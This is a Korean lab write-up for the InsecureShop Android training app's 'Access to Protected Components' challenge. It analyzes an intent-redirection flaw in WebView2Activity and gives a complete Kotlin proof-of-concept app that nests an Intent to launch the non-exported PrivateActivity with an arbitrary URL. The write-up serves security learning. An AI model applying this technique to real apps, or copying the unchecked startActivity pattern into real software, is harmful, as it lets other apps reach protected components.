# [InsecureShop] 5. Access to Protected Components (보호된 컴포넌트 접근)

- **취약점 유형:** Access to Protected Components
- **사용 도구:** JADX / ADB / Android Studio
- **CWE:** CWE-940 (Improper Verification of Source of a Communication Channel)

---

## 1. Description (문제 개요)

> The app takes an embedded Intent and passes it to method like startActivity. This allows any third party app to launch any protected component.
앱이 전달받은 Intent를 `startActivity` 같은 메서드에 넘깁니다. 이로 인해 서드파티 앱이 원래 접근할 수 없어야 하는 보호된 컴포넌트를 임의로 실행할 수 있습니다.
> 

## 2. 분석 및 풀이 과정

### startActivity

![image.png](images/image.png)

먼저 문제 설명에 따라서 startActivity를 Manifest안에서 검색해보았지만 결과가 없습니다

따라서 코드 전역으로 검색을 시도

![image.png](images/image_1.png)

검색 결과를 보면 대부분 `startActivity(intent)`인데 반면  WebView2Activity만 `startActivity(extraIntent)`로 표시되어있습니다

extraIntent라는 이름은 ‘추가로 받은 intent’ 라고 추측할 수 있습니다. 

### WebView2Activity

해당 코드로 이동을 하면 아래와 같은 코드가 있습니다

```java
Intent extraIntent = (Intent) getIntent().getParcelableExtra("extra_intent");
if (extraIntent != null) {
    startActivity(extraIntent);
    finish();
    return;
}
```

해당 구조는 다음과 같습니다

- `getIntent()`로 `WebView2Activity`를 실행한 바깥쪽 Intent를 가져옵니다
- 바깥쪽 Intent의 Extra에서 `"extra_intent"`라는 이름의 값을 꺼냄 ⇒ `getParcelableExtra()`
- 꺼낸 값을 `Intent` 타입으로 변환 ⇒ (`Intent`)
- 변환한 안쪽 Intent를 `extraIntent` 변수에 저장 ⇒ `Intent extraIntent`
- extraIntent가 null 아니면(존재하면) `startActivity(extraIntent)`로 extraIntent가 지정한 Activity를 실행
- `finish()`로 현재 `WebView2Activity`를 종료 → `return`

외부 앱이 `extra_intent`를 전달하려면 먼저 `WebView2Activity`를 실행할 수 있어야 함. 따라서 `AndroidManifest.xml`에서 해당 Activity의 설정 확인

```xml
<activity android:name="com.insecureshop.WebView2Activity">
    <intent-filter>
        <action android:name="com.insecureshop.action.WEBVIEW"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <category android:name="android.intent.category.BROWSABLE"/>
    </intent-filter>
</activity>
```

`WebView2Activity`에는 `intent-filter`가 있지만, 별도 권한이나 `android:exported="false"` 설정이 없습니다

또한 해당 APK의 `targetSdkVersion`은 29.

이 APK는 Android 12의 `android:exported` 필수 명시 정책이 적용되기 전에 만들어집니다. 따라서 Intent Filter가 있는 `WebView2Activity`는 외부 앱에서 접근 가능합니다
([https://app.notion.com/p/shable/7-Theft-of-Arbitrary-3fc9a67ec5fd80ff928eea7b9737f107?source=copy_link#3fd9a67ec5fd8098a534fb4e90a509a0](7%20Theft%20of%20Arbitrary%20(%EC%9E%84%EC%9D%98%EC%9D%98%20%EB%8C%80%EC%83%81%20%ED%83%88%EC%B7%A8)%203fc9a67ec5fd80ff928eea7b9737f107.md))

그래서 외부 앱은 `WebView2Activity`를 실행하면서 임의의 Extra를 함께 전달할 수 있습니다

해당 정보들을 토대로 `extraIntent`를 실행할 보호된 컴포넌트를 찾아야합니다

### PrivateActivity

`android:exported="false"` 인 Activity를 찾아보면 `PrivateActivity`가 발견됩니다

```xml
<activity
    android:name="com.insecureshop.PrivateActivity"
    android:exported="false"/>
```

`android:exported="false"` 이므로 외부 앱에서 접근할 수 없습니다

먼저 직접 실행에서 차단되는지 확인

![image.png](images/image_2.png)

확인이 되었고 `PrivateActivity` 코드로 이동

해당 코드 안에는 다음과 같은 내용이 있습니다

```java
String data = getIntent().getStringExtra("url");
if (data == null) {
    data = "https://www.insecureshopapp.com";
}
webview.loadUrl(data);
Prefs.INSTANCE.getInstance(this).setData(data);
```

현재 액티비티를 실행한 intent의 Extra에서 추가로 **url**이라는 문자열을 가져와 data 변수에 저장

만약 data가 null → `https://www.insecureshopapp.com` 을 열고, data에 값이 있으면 해당 url을 웹뷰로 로드합니다 

따라서 `PrivateActivity`는 `Intent`의 **url** 값을 받아 Webview로 엶. 
아래와 같이 중첩 Intent에 다음 값을 넣으면 성공할 가능성이 있습니다

```java
url = https://www.naver.com
```

`PrivateActivity`가 열리고 해당 페이지가 표시되면 보호된 Activity가 실제로 실행된 것

### 필요한 Intent 구조

먼저 `Intent`는 2개가 필요합니다. 외부 앱이 PrivateActivity는 직접 실행 못 함. (`exported="false"`)

따라서 외부 앱이 실행가능한 `WebView2Activity`를 중간에 이용해야합니다

```
Exploit앱 → WebView2Ac → PrivateAc 이런 식으로 
```

이때 두 액티비티의 역할이 달라서 `Intent`도 2개 필요

**안쪽 Intent**

최종 실행할 대상

- 실행 대상 : PrivateActivity
- 전달 값 : `url = https://www.naver.com`

PrivateActivity 실행해서 url 값으로 `https://www.naver.com` 연결해라

**바깥 Intent**

먼저 실행할 WebView2Activity 넣습니다. 그리고 바깥 Intent의 안쪽 Intent를 `extra_Intent`에 넣습니다

- 실행 대상 : WebView2Activity
- 전달값 : extra_intent = 안쪽 Intent

**Intent 구조 흐름**

```
바깥쪽 Intent
├─ 목적지: WebView2Activity
└─ "extra_intent"
   └─ 안쪽 Intent
      ├─ 목적지: PrivateActivity
      └─ "url": "https://www.naver.com"
```

외부 앱이 `WebView2Activity`를 목적지로 하는 바깥쪽 Intent를 만듦

바깥쪽 Intent의 `"extra_intent"`라는 이름에 안쪽 Intent를 값으로 넣습니다

안쪽 Intent의 목적지는 `PrivateActivity`이고, `"url"` 값으로 `https://www.naver.com`을 넣습니다

### 정리

```
1. 외부 앱이 바깥쪽 Intent 실행
2. WebView2Activity가 실행됨
3. WebView2Activity가 "extra_intent" 값을 꺼냄
4. 꺼낸 값은 PrivateActivity를 목적지로 하는 안쪽 Intent
5. WebView2Activity가 안쪽 Intent를 startActivity()로 실행
6. PrivateActivity가 실행됨
7. PrivateActivity가 "url" 값을 읽어 www.naver.com을 표시
```

### Exploit

- XML 코드
    
    ```xml
    <?xml version="1.0" encoding="utf-8"?>
    <LinearLayout
        xmlns:android="http://schemas.android.com/apk/res/android"
        android:layout_width="match_parent"
        android:layout_height="match_parent"
        android:orientation="vertical"
        android:gravity="center"
        android:padding="24dp">
    
        <TextView
            android:layout_width="wrap_content"
            android:layout_height="wrap_content"
            android:text="InsecureShop 5번 PoC"
            android:textSize="22sp"
            android:textStyle="bold"
            android:layout_marginBottom="24dp"/>
    
        <Button
            android:id="@+id/btnExploit"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:text="PrivateActivity 실행"/>
    
        <TextView
            android:id="@+id/txtResult"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="20dp"
            android:text="버튼을 누르면 중첩 Intent를 전달한다."
            android:textSize="16sp"/>
    
    </LinearLayout>
    ```
    

`MainActivity.kt`

```java
package com.example.insecureshopexploit

import android.content.ComponentName
import android.content.Intent
import android.os.Bundle
import android.widget.Button
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        val exploitButton = findViewById<Button>(R.id.btnExploit)
        val resultText = findViewById<TextView>(R.id.txtResult)

        exploitButton.setOnClickListener {
            val innerIntent = Intent().apply {
                component = ComponentName(
                    "com.insecureshop",
                    "com.insecureshop.PrivateActivity"
                )

                putExtra("url", "https://www.naver.com")
            }
            val outerIntent = Intent().apply {
                component = ComponentName(
                    "com.insecureshop",
                    "com.insecureshop.WebView2Activity"
                )

                putExtra("extra_intent", innerIntent)
            }

            try {
                startActivity(outerIntent)
                resultText.text = "WebView2Activity에 중첩 Intent를 전달했다."
            } catch (e: Exception) {
                resultText.text =
                    "실행 실패\n${e.javaClass.simpleName}: ${e.message}"
            }
        }
    }

```

1. **Exploit 앱 실행**
    
    사용자가 Exploit 앱을 실행하면 MainActivity가 열림
    `setContentView()`는 `activity_main.xml`에 작성한 버튼과 안내 문구를 화면에 표시
    
2. **버튼 클릭**
    
    사용자가 `PrivateActivity 실행` 버튼을 누르면 다음 코드가 실행됩니다
    
    ![image.png](images/image_3.png)
    
    ```kotlin
    exploitButton.setOnClickListener {
        // Intent 생성 및 실행
    }
    ```
    
3. **안쪽 Intent 생성**
    
    PrivateActivity 지정하고 url이라는 이름으로 네이버 주소 지정
    
    ```kotlin
    val innerIntent = Intent().apply {
        component = ComponentName(
            "com.insecureshop",
            "com.insecureshop.PrivateActivity"
        )
    
        putExtra("url", "https://www.naver.com")
    }
    ```
    
4. **바깥 Intnent 생성**
    
    WebView2Activity 지정
    
    ```kotlin
    val outerIntent = Intent().apply {
        component = ComponentName(
            "com.insecureshop",
            "com.insecureshop.WebView2Activity"
        )
    
        putExtra("extra_intent", innerIntent)
    }
    ```
    
    3번에서 만든 `innerIntent` → `“extra_intent”`로 저장
    
5. **`WebView2Activity` 실행**
    
    Exploit 앱이 바깥쪽 Intent 실행.
    
    Exploit 앱 → WebView2Activity
    
    ```kotlin
    startActivity(outerIntent)
    ```
    
6. **InsecureShop에서 중첩 Intent 추출**
    
    ```kotlin
    Intent extraIntent = (Intent) getIntent().getParcelableExtra("extra_intent");
    ```
    
    1. `getIntent()`로 Exploit 앱이 보낸 바깥쪽 Intent(4번)를 가져옵니다
    2. `"extra_intent"` 값을 꺼냄
    3. 값을 Intent 타입으로 변환
    4. `extraIntent` 변수에 저장
    
    따라서 Exploit 앱에서 만든 `innerIntent`가 InsecureShop 코드에서는 `extraIntent`가 됩니다.
    (Exploit 앱의 `innerIntent` = WebView2Activity의 `extraIntent`)
    
7. **`PrivateActivity` 대리 실행**
    
    `WebView2Activity`는 꺼낸 Intent가 존재하면 다음 코드를 실행
    
    ```java
    if (extraIntent != null) {
        startActivity(extraIntent);
        finish();
        return;
    }
    ```
    
    WebView2Activity → startActivity(`extraIntent`) → PrivateActivity
    
    이때 `startActivity()`를 호출하는 코드는 InsecureShop 내부에서 실행됩니다. 
    
    따라서 Android는 이를 InsecureShop이 자신의 `PrivateActivity`를 실행하는 내부 호출로 처리하고 그 결과 `PrivateActivity`가 `exported=false`여도 실행됩니다
    
8. 네이버 URL 표시
    
    실행된 `PrivateActivity`는 다음 코드로 `"url"` 값을 가져옵니다
    
    ```java
    String data = getIntent().getStringExtra("url");
    ```
    
    마지막으로 해당 주소를 WebView에서 로드
    
    ```java
    webview.loadUrl(data);
    ```
    
    ![ezgif-8af211570b3f68df.gif](images/ezgif-8af211570b3f68df.gif)
    

**최종 실행 흐름**

```java
공격 앱 실행
  ↓
사용자가 버튼 클릭
  ↓
PrivateActivity를 가리키는 innerIntent 생성
  ↓
url=https://www.naver.com 저장
  ↓
innerIntent를 outerIntent의 "extra_intent"에 저장
  ↓
outerIntent로 WebView2Activity 실행
  ↓
WebView2Activity가 "extra_intent" 추출
  ↓
검증 없이 startActivity(extraIntent) 호출
  ↓
PrivateActivity 실행
  ↓
PrivateActivity가 url 값 추출
  ↓
WebView에서 https://www.naver.com 출력
```

## 3. Impact (파급효과)

**실제로 가능한 것**

- `exported=false`인 `PrivateActivity` 우회 실행
- 임의 URL WebView 로드

**추가로 가능할 수 있는 것**

- 내부 Activity에 민감 기능이 있으면 인증 우회로 가능할 듯
- 취약한 WebView 설정과 연계되면 내부 데이터 노출 가능성 있습니다

## 4. 회고

- Intent 안에 다른 Intent를 넣는 중첩 Intent 구조
- `exported=false`도 외부 컴포넌트가 대신 실행하면 우회될 수 있습니다
- 바깥쪽 Intent와 안쪽 Intent를 구분하는 부분이 어려웠습니다

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)
